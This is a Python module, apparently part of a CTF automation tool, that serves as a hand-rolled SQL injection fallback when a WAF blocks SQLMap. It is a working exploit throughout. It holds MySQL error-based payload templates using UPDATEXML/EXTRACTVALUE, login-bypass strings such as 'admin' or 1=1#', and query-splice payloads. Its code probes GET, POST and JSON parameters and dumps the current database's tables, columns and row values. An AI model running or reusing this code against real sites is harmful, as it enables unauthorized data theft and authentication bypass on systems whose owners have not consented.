"""Small, deliberately narrow manual-style fallback for CTF web challenges.

SQLMap is the primary engine. This module exists for the cases where a WAF
rejects SQLMap's generic requests and a human would normally switch to
hand-written error-based payloads:

1. find a GET parameter that accepts a compact MySQL error-based payload;
2. read strings through UPDATEXML/EXTRACTVALUE error output;
3. enumerate the current database, tables, columns and row values.

It is not a general SQL injection engine. It only supports GET query
parameters, MySQL/MariaDB error-based payloads, and the string functions
that the chosen payload template can still reach past the WAF.
"""

from __future__ import annotations

import html
import json
import re
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from http.cookiejar import CookieJar
from typing import Callable, Iterable

DEFAULT_CHUNK = 28
DEFAULT_MAX_REQUESTS = 280
DEFAULT_DEADLINE_SECONDS = 90.0
DEFAULT_MAX_VALUE_LENGTH = 2048
DEFAULT_MAX_TABLES = 8
DEFAULT_MAX_COLUMNS = 16

SYSTEM_SCHEMAS = {"information_schema", "mysql", "performance_schema", "sys"}

XPATH_RE = re.compile(r"XPATH syntax error:\s*'([^']*)'", re.IGNORECASE)
SQL_ERROR_RE = re.compile(
    r"(SQL syntax|XPATH syntax error|mysql_fetch|Warning:\s*mysql|"
    r"You have an error in your SQL|unclosed quotation mark|SQLSTATE)",
    re.IGNORECASE,
)
WAF_HINTS = (
    "waf",
    "forbidden",
    "blocked",
    "access denied",
    "security verification",
    "安全验证",
    "拦截",
    "防火墙",
    "黑客",
    "请求异常",
)

LOGIN_HINTS = (
    "login",
    "sign in",
    "username",
    "password",
    "wrong username",
    "invalid",
    "wrong",
    "错误",
    "失败",
    "登录",
    "用户名",
    "密码",
)

LOGIN_FIELD_NAMES = {
    "username",
    "user",
    "userid",
    "account",
    "login",
    "password",
    "passwd",
    "pwd",
    "pass",
}

LOGIN_BYPASS_PAYLOADS: tuple[str, ...] = (
    "' or 1#",
    "' or 1=1#",
    "' or '1'='1'#",
    "admin' or 1#",
    "admin' or 1=1#",
    "admin' or '1'='1'#",
    "admin'#",
    "' or 1-- -",
    "' or '1'='1'-- -",
    'admin" or 1#',
    'admin" or "1"="1"#',
    "1'or((1)like(1))#",
    "1'or(1)#",
)

EXPRESSION_SPLICE_PAYLOADS: tuple[str, ...] = (
    "*,1",
    "*,flag",
    "*,database()",
    "1,2",
)


class ManualAbort(Exception):
    """Raised when the manual fallback must stop (cancel, deadline, limit)."""


class ManualQueryError(Exception):
    """Raised when an error-based query does not return usable SQL output."""


@dataclass(frozen=True)
class PayloadTemplate:
    name: str
    template: str
    dbms: str = "MySQL"


@dataclass(frozen=True)
class InjectionPoint:
    parameter_index: int
    parameter_name: str
    template: PayloadTemplate
    database: str


@dataclass
class ManualWafResult:
    injection_found: bool = False
    dbms: str | None = None
    injection_parameters: list[str] = field(default_factory=list)
    flags: list[str] = field(default_factory=list)
    database: str = ""
    tables: list[str] = field(default_factory=list)
    columns: dict[str, list[str]] = field(default_factory=dict)
    request_count: int = 0
    aborted: bool = False
    error: str = ""


TEMPLATES: tuple[PayloadTemplate, ...] = (
    PayloadTemplate(
        "紧凑 OR + UPDATEXML",
        "1'or(updatexml(1,concat(0x7e,{expr},0x7e),1))#",
    ),
    PayloadTemplate(
        "紧凑 XOR + UPDATEXML",
        "1'xor(updatexml(1,concat(0x7e,{expr},0x7e),1))#",
    ),
    PayloadTemplate(
        "紧凑 OR + EXTRACTVALUE",
        "1'or(extractvalue(1,concat(0x7e,{expr},0x7e)))#",
    ),
    PayloadTemplate(
        "空格 OR + UPDATEXML",
        "1' or updatexml(1,concat(0x7e,{expr},0x7e),1)#",
    ),
    PayloadTemplate(
        "空格 OR + EXTRACTVALUE",
        "1' or extractvalue(1,concat(0x7e,{expr},0x7e))#",
    ),
    PayloadTemplate(
        "紧凑 OR + UPDATEXML（双引号）",
        '1"or(updatexml(1,concat(0x7e,{expr},0x7e),1))#',
    ),
    PayloadTemplate(
        "括号闭合 + UPDATEXML",
        "1')or(updatexml(1,concat(0x7e,{expr},0x7e),1))#",
    ),
)


def _normalise_headers(raw: str) -> list[tuple[str, str]]:
    headers: list[tuple[str, str]] = []
    for line in raw.replace("\r\n", "\n").replace("\r", "\n").split("\n"):
        line = line.strip()
        if not line or ":" not in line:
            continue
        name, value = line.split(":", 1)
        name = name.strip()
        value = value.strip()
        if name and "\n" not in value and "\r" not in value:
            headers.append((name, value))
    return headers


def _replace_query_parameter(
    url: str,
    parameter_index: int,
    value: str,
) -> str:
    parts = urllib.parse.urlsplit(url)
    pairs = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
    if parameter_index < 0 or parameter_index >= len(pairs):
        raise ValueError("query parameter index out of range")
    pairs[parameter_index] = (pairs[parameter_index][0], value)
    query = urllib.parse.urlencode(pairs, doseq=True)
    return urllib.parse.urlunsplit(
        (parts.scheme, parts.netloc, parts.path, query, parts.fragment)
    )


def _extract_xpath_value(body: str) -> str | None:
    match = XPATH_RE.search(body)
    if not match:
        return None
    value = html.unescape(match.group(1))
    if value.startswith("~"):
        value = value[1:]
    if value.endswith("~"):
        value = value[:-1]
    return value


def _classify_response(status: int, body: str) -> str:
    if status in {403, 406, 429, 503}:
        return "blocked"
    lowered = body.lower()
    if "xpath syntax error" in lowered:
        return "sql_error"
    if SQL_ERROR_RE.search(body):
        return "sql_error"
    if any(hint in lowered for hint in WAF_HINTS):
        return "blocked"
    return "normal"


def _response_flags(session: _Session, body: str, flag_re: re.Pattern[str]) -> list[str]:
    parts = [body]
    parts.extend(
        f"{name}: {value}"
        for name, value in getattr(session, "last_headers", [])
    )
    parts.extend(
        f"{name}={value}"
        for name, value in getattr(session, "last_cookies", [])
    )
    flags: list[str] = []
    for match in flag_re.finditer("\n".join(parts)):
        flag = match.group(1) if match.lastindex == 1 else match.group(0)
        if flag and flag not in flags:
            flags.append(flag)
    return flags


class _Session:
    def __init__(
        self,
        *,
        cookie: str,
        headers: str,
        timeout: float,
        cancel_check: Callable[[], bool] | None,
        deadline: float,
        max_requests: int,
    ) -> None:
        self.timeout = timeout
        self.cancel_check = cancel_check
        self.deadline = deadline
        self.max_requests = max_requests
        self.requests = 0
        self.cookies = CookieJar()
        self.headers: dict[str, str] = {
            "User-Agent": (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/131.0.0.0 Safari/537.36"
            ),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        }
        for name, value in _normalise_headers(headers):
            if name.lower() == "host":
                continue
            self.headers[name] = value
        if cookie and not any(name.lower() == "cookie" for name in self.headers):
            self.headers["Cookie"] = cookie
        if not any(name.lower() == "user-agent" for name in self.headers):
            self.headers["User-Agent"] = (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/131.0.0.0 Safari/537.36"
            )
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.cookies),
        )
        self.last_headers: list[tuple[str, str]] = []
        self.last_cookies: list[tuple[str, str]] = []
        self.last_final_url = ""

    def _check_limits(self) -> None:
        if self.cancel_check is not None and self.cancel_check():
            raise ManualAbort("任务已取消")
        if time.monotonic() >= self.deadline:
            raise ManualAbort("手注探测超过时间上限")
        if self.requests >= self.max_requests:
            raise ManualAbort("手注探测达到请求数量上限")

    def _request(
        self,
        method: str,
        url: str,
        body: str = "",
        content_type: str = "",
    ) -> tuple[int, str, str]:
        self._check_limits()
        self.requests += 1
        request_headers = dict(self.headers)
        data: bytes | None = None
        if method == "POST":
            data = body.encode("utf-8")
            if content_type:
                request_headers["Content-Type"] = content_type
        request = urllib.request.Request(url, data=data, headers=request_headers, method=method)
        status = 0
        raw = b""
        response_headers: list[tuple[str, str]] = []
        final_url = url
        try:
            response = self.opener.open(request, timeout=self.timeout)
            with response:
                status = getattr(response, "status", 200)
                raw = response.read(1_000_000)
                response_content_type = response.headers.get("Content-Type", "")
                charset = response.headers.get_content_charset() or ""
                response_headers = list(response.headers.items())
                final_url = response.geturl()
        except urllib.error.HTTPError as exc:
            status = exc.code
            final_url = exc.geturl() if hasattr(exc, "geturl") else url
            try:
                raw = exc.read(1_000_000)
            except Exception:
                raw = b""
            response_content_type = exc.headers.get("Content-Type", "") if exc.headers else ""
            charset = exc.headers.get_content_charset() or "" if exc.headers else ""
            response_headers = list(exc.headers.items()) if exc.headers else []
        except Exception as exc:  # network or URL errors are reported by the caller
            raise ManualQueryError(f"请求失败：{exc}") from exc

        text = ""
        for encoding in (charset, "utf-8", "gb18030"):
            if not encoding:
                continue
            try:
                text = raw.decode(encoding)
                break
            except (LookupError, UnicodeDecodeError):
                continue
        if not text:
            text = raw.decode("utf-8", "replace")
        self.last_headers = response_headers
        self.last_cookies = [
            (cookie.name, cookie.value)
            for cookie in self.cookies
        ]
        self.last_final_url = final_url
        return status, response_content_type, text

    def get(self, url: str) -> tuple[int, str, str]:
        return self._request("GET", url)

    def post(
        self,
        url: str,
        body: str,
        content_type: str = "",
    ) -> tuple[int, str, str]:
        return self._request("POST", url, body, content_type)


class _Probe:
    def __init__(
        self,
        *,
        target_url: str,
        session: _Session,
        log: Callable[[str], None],
        flag_re: re.Pattern[str] | None = None,
    ) -> None:
        self.target_url = target_url
        self.session = session
        self.log = log
        self.flag_re = flag_re
        parts = urllib.parse.urlsplit(target_url)
        self.parameters = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
        self.baseline_ok = False
        self.baseline_body = ""
        self.baseline_flags: list[str] = []

    def _url_for(self, index: int, value: str) -> str:
        return _replace_query_parameter(self.target_url, index, value)

    def _payload_for(self, template: PayloadTemplate, expression: str) -> str:
        return template.template.format(expr=expression)

    def find_injection(self) -> tuple[InjectionPoint, int, str] | None:
        if not self.parameters:
            self.log("[手注] 目标 URL 没有 GET 查询参数，跳过手注探测。")
            return None
        try:
            baseline_status, _, baseline_body = self.session.get(self.target_url)
        except ManualAbort:
            raise
        except ManualQueryError as exc:
            self.log(f"[手注] 无法访问目标，跳过手注探测：{exc}")
            return None
        if baseline_status >= 400:
            self.log(
                f"[手注] 目标基础请求返回 HTTP {baseline_status}，跳过手注探测。"
            )
            return None
        self.baseline_ok = True
        self.baseline_body = baseline_body
        if self.flag_re is not None:
            baseline_flags = _response_flags(self.session, baseline_body, self.flag_re)
            if baseline_flags:
                self.baseline_flags = baseline_flags
                self.log(
                    "[手注] 目标基线响应已包含 flag："
                    + ", ".join(baseline_flags)
                    + "；跳过后续注入探测。"
                )
                return None
        parameters = self.parameters
        if len(parameters) > 8:
            self.log("[手注] GET 参数超过 8 个，只测试前 8 个。")
            parameters = parameters[:8]
        self.log(
            "[手注] 开始探测 GET 参数："
            + ", ".join(name for name, _ in parameters)
        )
        for index, (name, _) in enumerate(parameters):
            failures: list[str] = []
            sql_errors = 0
            blocked = 0
            for template in TEMPLATES:
                payload = self._payload_for(template, "database()")
                try:
                    status, _, body = self.session.get(self._url_for(index, payload))
                except ManualAbort:
                    raise
                except ManualQueryError as exc:
                    self.log(f"[手注] 参数 {name} / {template.name}：{exc}")
                    continue
                value = _extract_xpath_value(body)
                if value is not None:
                    self.log(
                        f"[手注] 命中参数 {name}；模板：{template.name}；"
                        f"数据库：{value or '(空)'}"
                    )
                    return InjectionPoint(index, name, template, value), status, body
                kind = _classify_response(status, body)
                if kind == "sql_error":
                    sql_errors += 1
                elif kind == "blocked":
                    blocked += 1
                failures.append(template.name)
            summary = f"[手注] 参数 {name} 未命中（尝试 {len(failures)} 个模板"
            if sql_errors:
                summary += f"，SQL 报错 {sql_errors} 次"
            if blocked:
                summary += f"，疑似 WAF 拦截 {blocked} 次"
            summary += "）。"
            self.log(summary)
        return None

    def try_login_bypass(
        self,
        flag_re: re.Pattern[str],
    ) -> ManualWafResult | None:
        if not self.baseline_ok or not self.parameters:
            return None
        lowered = self.baseline_body.lower()
        if not any(hint in lowered for hint in LOGIN_HINTS):
            return None
        self.log("[手注] 未发现报错注入，尝试常见登录绕过 payload。")
        for index, (name, _) in enumerate(self.parameters[:8]):
            for payload in LOGIN_BYPASS_PAYLOADS:
                try:
                    status, _, body = self.session.get(self._url_for(index, payload))
                except ManualAbort:
                    raise
                except ManualQueryError as exc:
                    self.log(f"[手注] 参数 {name} / 登录绕过失败：{exc}")
                    continue
                flags = _response_flags(self.session, body, flag_re)
                if flags:
                    self.log(
                        f"[手注] 登录绕过命中：参数 {name}；payload：{payload!r}；"
                        f"flag：{', '.join(flags)}"
                    )
                    return ManualWafResult(
                        injection_found=True,
                        injection_parameters=[f"{name} (GET)"],
                        flags=flags,
                    )
        self.log("[手注] 登录绕过未命中。")
        return None


def _try_post_login_bypass(
    *,
    target_url: str,
    post_data: str,
    headers: str,
    session: _Session,
    log: Callable[[str], None],
    flag_re: re.Pattern[str],
) -> ManualWafResult | None:
    stripped = post_data.strip()
    if not stripped:
        return None
    content_type_header = ""
    for name, value in _normalise_headers(headers):
        if name.lower() == "content-type":
            content_type_header = value
            break
    is_json = "json" in content_type_header.lower() or (
        not content_type_header and stripped.startswith(("{", "["))
    )
    if is_json:
        try:
            parsed = json.loads(stripped)
        except (TypeError, ValueError):
            log("[手注] POST Body 不是合法 JSON，跳过 POST 登录绕过。")
            return None
        if not isinstance(parsed, dict):
            log("[手注] POST JSON 不是对象，跳过 POST 登录绕过。")
            return None
        keys = [key for key, value in parsed.items() if isinstance(value, str)]
        if not keys:
            return None
        content_type = content_type_header or "application/json"

        def build(field: object, payload: str) -> str:
            updated = dict(parsed)
            updated[str(field)] = payload
            return json.dumps(updated, ensure_ascii=False)

        labels = [(key, f"{key} (JSON)") for key in keys]
        field_names = keys
    else:
        pairs = urllib.parse.parse_qsl(stripped, keep_blank_values=True)
        if not pairs:
            return None
        content_type = content_type_header or "application/x-www-form-urlencoded"

        def build(field: object, payload: str) -> str:
            updated = list(pairs)
            index = int(field)
            updated[index] = (updated[index][0], payload)
            return urllib.parse.urlencode(updated)

        labels = [(index, f"{name} (POST)") for index, (name, _) in enumerate(pairs)]
        field_names = [name for name, _ in pairs]

    try:
        baseline_status, _, baseline_body = session.post(target_url, stripped, content_type)
    except ManualAbort:
        raise
    except ManualQueryError as exc:
        log(f"[手注] POST 基线请求失败：{exc}")
        return None
    if baseline_status >= 400:
        log(f"[手注] POST 基线请求返回 HTTP {baseline_status}，跳过登录绕过。")
        return None
    baseline_flags = _response_flags(session, baseline_body, flag_re)
    if baseline_flags:
        log(
            "[手注] POST 基线响应已包含 flag："
            + ", ".join(baseline_flags)
            + "；跳过后续登录绕过。"
        )
        return ManualWafResult(
            injection_found=True,
            injection_parameters=["POST 响应"],
            flags=baseline_flags,
        )
    if re.search(r"\bArray\s*\(", baseline_body):
        log("[手注] 检测到数组输出，尝试查询拼接 payload。")
        for field, label in labels:
            for payload in EXPRESSION_SPLICE_PAYLOADS:
                try:
                    _, _, body = session.post(
                        target_url,
                        build(field, payload),
                        content_type,
                    )
                except ManualAbort:
                    raise
                except ManualQueryError as exc:
                    log(f"[手注] {label} / 查询拼接失败：{exc}")
                    continue
                flags = _response_flags(session, body, flag_re)
                if flags:
                    display = label.replace(" (POST)", " (POST, 查询拼接)").replace(
                        " (JSON)", " (JSON, 查询拼接)"
                    )
                    log(
                        f"[手注] 查询拼接命中：{label}；payload：{payload!r}；"
                        f"flag：{', '.join(flags)}"
                    )
                    return ManualWafResult(
                        injection_found=True,
                        dbms="MySQL",
                        injection_parameters=[display],
                        flags=flags,
                    )
        log("[手注] 查询拼接未命中。")
    lowered = baseline_body.lower()
    looks_like_login = any(hint in lowered for hint in LOGIN_HINTS) or any(
        name.lower() in LOGIN_FIELD_NAMES for name in field_names
    )
    if not looks_like_login:
        log("[手注] POST 响应不像登录页，跳过 POST 登录绕过。")
        return None

    log("[手注] 未发现报错注入，尝试 POST/JSON 登录绕过 payload。")
    for field, label in labels:
        for payload in LOGIN_BYPASS_PAYLOADS:
            try:
                status, _, body = session.post(target_url, build(field, payload), content_type)
            except ManualAbort:
                raise
            except ManualQueryError as exc:
                log(f"[手注] {label} / 登录绕过失败：{exc}")
                continue
            flags = _response_flags(session, body, flag_re)
            if flags:
                log(
                    f"[手注] 登录绕过命中：{label}；payload：{payload!r}；"
                    f"flag：{', '.join(flags)}"
                )
                return ManualWafResult(
                    injection_found=True,
                    injection_parameters=[label],
                    flags=flags,
                )
    log("[手注] POST 登录绕过未命中。")
    return None


class _Extractor:
    def __init__(
        self,
        *,
        session: _Session,
        probe: _Probe,
        point: InjectionPoint,
        log: Callable[[str], None],
        flag_re: re.Pattern[str],
    ) -> None:
        self.session = session
        self.probe = probe
        self.point = point
        self.log = log
        self.flag_re = flag_re

    def _request(self, expression: str) -> str:
        payload = self.probe._payload_for(self.point.template, expression)
        url = self.probe._url_for(self.point.parameter_index, payload)
        status, _, body = self.session.get(url)
        value = _extract_xpath_value(body)
        if value is not None:
            return value
        kind = _classify_response(status, body)
        snippet = re.sub(r"\s+", " ", body).strip()[:180]
        raise ManualQueryError(
            f"没有可用的报错回显（{kind}, HTTP {status}, 响应：{snippet}）"
        )

    def _length(self, expression: str) -> int:
        value = self._request(f"length({expression})").strip()
        if not re.fullmatch(r"\d+", value):
            raise ManualQueryError(f"长度回显不可解析：{value!r}")
        return int(value)

    def extract_string(self, expression: str, *, max_length: int) -> str:
        total = self._length(expression)
        if total > max_length:
            self.log(
                f"[手注] 字符串长度 {total} 超过上限 {max_length}，只提取前 {max_length} 个字符。"
            )
            total = max_length
        if total <= 0:
            return ""
        pieces: list[str] = []
        end = total
        while end > 0:
            start = max(1, end - (DEFAULT_CHUNK - 1))
            length = end - start + 1
            chunk = self._request(
                f"right(left({expression},{end}),{length})"
            )
            pieces.append(chunk)
            end = start - 1
        return "".join(reversed(pieces))

    @staticmethod
    def _safe_identifier(name: str) -> bool:
        return bool(re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*", name))

    def run(self) -> ManualWafResult:
        result = ManualWafResult(
            injection_found=True,
            dbms=self.point.template.dbms,
            injection_parameters=[f"{self.point.parameter_name} (GET)"],
            database=self.point.database,
        )
        if self.point.database:
            self.log(f"[手注] 当前数据库：{self.point.database}")

        tables: list[str] = []
        try:
            tables_expr = (
                "(select(group_concat(table_name))"
                "from(information_schema.tables)"
                "where(table_schema)like(database()))"
            )
            raw_tables = self.extract_string(
                tables_expr, max_length=DEFAULT_MAX_VALUE_LENGTH
            )
            tables = [name for name in raw_tables.split(",") if name]
        except ManualAbort:
            result.aborted = True
            self.log("[手注] 枚举数据表时达到时间/请求上限，返回已提取结果。")
        except Exception as exc:  # noqa: BLE001 - keep partial results
            self.log(f"[手注] 枚举数据表失败：{exc}")
        result.tables = tables
        if tables:
            self.log("[手注] 数据表：" + ", ".join(tables))

        for table in tables:
            if not self._safe_identifier(table):
                self.log(f"[手注] 跳过名称包含特殊字符的表：{table!r}")
                continue
            if len(result.columns) >= DEFAULT_MAX_TABLES:
                self.log(f"[手注] 表数量达到上限 {DEFAULT_MAX_TABLES}，停止枚举。")
                break
            try:
                table_hex = table.encode("utf-8").hex()
                columns_expr = (
                    "(select(group_concat(column_name))"
                    "from(information_schema.columns)"
                    f"where(table_name)like(0x{table_hex}))"
                )
                raw_columns = self.extract_string(
                    columns_expr, max_length=DEFAULT_MAX_VALUE_LENGTH
                )
                columns = [name for name in raw_columns.split(",") if name]
            except ManualAbort:
                result.aborted = True
                self.log("[手注] 枚举字段时达到时间/请求上限，返回已提取结果。")
                break
            except Exception as exc:  # noqa: BLE001
                self.log(f"[手注] 表 {table} 的字段枚举失败：{exc}")
                continue
            result.columns[table] = columns
            if columns:
                self.log(f"[手注] 表 {table} 的字段：" + ", ".join(columns))
            for column in columns[:DEFAULT_MAX_COLUMNS]:
                if not self._safe_identifier(column):
                    continue
                try:
                    data_expr = f"(select(group_concat({column}))from({table}))"
                    value = self.extract_string(
                        data_expr, max_length=DEFAULT_MAX_VALUE_LENGTH
                    )
                except ManualAbort:
                    result.aborted = True
                    self.log("[手注] 提取数据时达到时间/请求上限，返回已提取结果。")
                    break
                except Exception as exc:  # noqa: BLE001
                    self.log(f"[手注] 提取 {table}.{column} 失败：{exc}")
                    continue
                safe_value = value.replace("\r", " ").replace("\n", " ")
                shown = safe_value if len(safe_value) <= 300 else safe_value[:300] + "…"
                self.log(f"[手注] {table}.{column} = {shown!r}")
                for match in self.flag_re.finditer(safe_value):
                    flag = match.group(1) if match.lastindex == 1 else match.group(0)
                    if flag and flag not in result.flags:
                        result.flags.append(flag)
            if result.aborted:
                break
        result.request_count = self.session.requests
        return result


def run_manual_waf(
    *,
    target_url: str,
    cookie: str,
    headers: str,
    post_data: str = "",
    timeout_seconds: float,
    flag_re: re.Pattern[str],
    log: Callable[[str], None],
    cancel_check: Callable[[], bool] | None = None,
    deadline_seconds: float = DEFAULT_DEADLINE_SECONDS,
    max_requests: int = DEFAULT_MAX_REQUESTS,
) -> ManualWafResult:
    """Run the compact error-based fallback and return what was found."""
    session = _Session(
        cookie=cookie,
        headers=headers,
        timeout=timeout_seconds,
        cancel_check=cancel_check,
        deadline=time.monotonic() + deadline_seconds,
        max_requests=max_requests,
    )
    probe = _Probe(
        target_url=target_url,
        session=session,
        log=log,
        flag_re=flag_re,
    )
    point: InjectionPoint | None = None
    try:
        found = probe.find_injection()
        if found is None:
            if probe.baseline_flags:
                return ManualWafResult(
                    injection_found=True,
                    injection_parameters=["GET 响应"],
                    flags=probe.baseline_flags,
                    request_count=session.requests,
                )
            bypass_result = probe.try_login_bypass(flag_re)
            if bypass_result is not None:
                bypass_result.request_count = session.requests
                return bypass_result
            if post_data:
                post_result = _try_post_login_bypass(
                    target_url=target_url,
                    post_data=post_data,
                    headers=headers,
                    session=session,
                    log=log,
                    flag_re=flag_re,
                )
                if post_result is not None:
                    post_result.request_count = session.requests
                    return post_result
            return ManualWafResult(request_count=session.requests)
        point = found[0]
        extractor = _Extractor(
            session=session,
            probe=probe,
            point=point,
            log=log,
            flag_re=flag_re,
        )
        result = extractor.run()
        result.request_count = session.requests
        if result.flags:
            log("[手注] 已提取到 flag 候选：" + ", ".join(result.flags))
        return result
    except ManualAbort as exc:
        result = ManualWafResult(
            injection_found=point is not None,
            dbms=point.template.dbms if point else None,
            injection_parameters=(
                [f"{point.parameter_name} (GET)"] if point else []
            ),
            database=point.database if point else "",
            request_count=session.requests,
            aborted=True,
            error=str(exc),
        )
        log(f"[手注] 已停止：{exc}")
        return result
    except Exception as exc:  # noqa: BLE001 - never break the SQLMap job
        log(f"[手注] 探测异常：{exc}")
        return ManualWafResult(
            injection_found=point is not None,
            dbms=point.template.dbms if point else None,
            injection_parameters=(
                [f"{point.parameter_name} (GET)"] if point else []
            ),
            database=point.database if point else "",
            request_count=session.requests,
            error=str(exc),
        )
